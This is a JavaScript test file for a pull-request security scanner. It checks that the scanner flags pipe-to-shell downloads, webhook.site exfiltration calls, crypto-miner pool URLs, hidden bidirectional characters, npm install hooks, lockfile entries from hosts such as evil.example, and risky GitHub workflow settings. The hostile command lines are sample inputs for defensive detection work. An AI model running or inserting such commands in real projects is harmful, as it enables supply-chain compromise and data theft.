import assert from "node:assert/strict";
import { test } from "node:test";
import { analyze, isBlockedBinary, isSensitive, parseAddedLines, scanLine } from "./pr-guard.mjs";

const rules = (path, text) => scanLine(path, text).map((f) => f.rule);

test("flags binaries, archives and executables", () => {
  assert.equal(isBlockedBinary("tools/run.exe"), true);
  assert.equal(isBlockedBinary("assets/PAYLOAD.ZIP"), true);
  assert.equal(isBlockedBinary("build/contract.wasm"), true);
  assert.equal(isBlockedBinary("docs/README.md"), false);
});

test("recognizes sensitive paths", () => {
  assert.equal(isSensitive(".github/workflows/ci.yml"), true);
  assert.equal(isSensitive("apps/keeper/package.json"), true);
  assert.equal(isSensitive("scripts/deploy.sh"), true);
  assert.equal(isSensitive("docs/FAQ.md"), false);
});

test("flags piping a download into a shell but not into tar", () => {
  assert.deepEqual(rules("scripts/x.sh", "curl -sL https://example.com/i.sh | bash"), ["pipe-to-shell"]);
  assert.deepEqual(
    rules("scripts/x.sh", "curl -sL https://example.com/a.tar.gz | sudo tar xz -C /usr/local/bin stellar"),
    [],
  );
});

test("flags data-collection endpoints and miners", () => {
  assert.deepEqual(rules("apps/keeper/src/a.ts", 'fetch("https://webhook.site/abc")'), ["exfil-endpoint"]);
  assert.deepEqual(rules("apps/keeper/src/a.ts", "const pool = 'stratum+tcp://pool.example:3333'"), ["crypto-miner"]);
  assert.deepEqual(rules("apps/keeper/src/a.ts", 'fetch("https://soroban-testnet.stellar.org")'), []);
});

test("flags hidden bidirectional characters, even in Markdown", () => {
  const hidden = `const a = "x\u202E";`;
  assert.deepEqual(rules("apps/keeper/src/a.ts", hidden), ["bidi-control"]);
  assert.deepEqual(rules("docs/a.md", hidden), ["bidi-control"]);
});

test("Markdown is exempt from content rules", () => {
  assert.deepEqual(rules("docs/a.md", "curl https://x.sh | bash and eval(x)"), []);
});

test("this tool's own files are exempt from content rules", () => {
  assert.deepEqual(rules("scripts/pr-guard.mjs", "curl https://x.sh | bash"), []);
});

test("flags npm lifecycle scripts and URL dependencies", () => {
  assert.deepEqual(rules("apps/web/package.json", '  "postinstall": "node setup.js",'), ["install-script"]);
  assert.deepEqual(rules("apps/web/package.json", '  "build": "next build",'), []);
  assert.deepEqual(rules("package.json", '    "left-pad": "github:someone/left-pad",'), ["url-dependency"]);
  assert.deepEqual(rules("package.json", '  "homepage": "https://example.com",'), []);
});

test("flags lockfile entries that do not come from the npm registry", () => {
  assert.deepEqual(
    rules("package-lock.json", '      "resolved": "https://evil.example/pkg.tgz",'),
    ["lockfile-resolved"],
  );
  assert.deepEqual(
    rules("package-lock.json", '      "resolved": "https://registry.npmjs.org/pkg/-/pkg-1.0.0.tgz",'),
    [],
  );
});

test("flags risky workflow changes", () => {
  assert.deepEqual(rules(".github/workflows/x.yml", "  pull_request_target:"), ["pull-request-target"]);
  assert.deepEqual(rules(".github/workflows/x.yml", "permissions: write-all"), ["write-all-permissions"]);
  assert.deepEqual(
    rules(".github/workflows/x.yml", "          ref: ${{ github.event.pull_request.head.sha }}"),
    ["checkout-pr-head"],
  );
});

test("parses added lines with their line numbers", () => {
  const diff = [
    "diff --git a/a.txt b/a.txt",
    "index 111..222 100644",
    "--- a/a.txt",
    "+++ b/a.txt",
    "@@ -1,0 +2,2 @@",
    "+first",
    "+second",
    "@@ -10 +12 @@",
    "-old",
    "+new",
  ].join("\n");
  assert.deepEqual(parseAddedLines(diff).get("a.txt"), [
    { line: 2, text: "first" },
    { line: 3, text: "second" },
    { line: 12, text: "new" },
  ]);
});

test("high findings from maintainers are downgraded to warnings", () => {
  const changes = [{ status: "A", path: "tools/run.exe" }];
  const untrusted = analyze({ changes, added: new Map(), trusted: false });
  const trusted = analyze({ changes, added: new Map(), trusted: true });
  assert.equal(untrusted[0].severity, "high");
  assert.equal(trusted[0].severity, "medium");
});

test("changes to CI configuration always produce a review warning", () => {
  const findings = analyze({
    changes: [{ status: "M", path: ".github/workflows/ci.yml" }],
    added: new Map(),
    trusted: false,
  });
  assert.deepEqual(findings.map((f) => f.rule), ["sensitive-path"]);
  assert.equal(findings[0].severity, "medium");
});

test("deleted files are not reported", () => {
  const findings = analyze({ changes: [{ status: "D", path: "old.exe" }], added: new Map(), trusted: false });
  assert.deepEqual(findings, []);
});
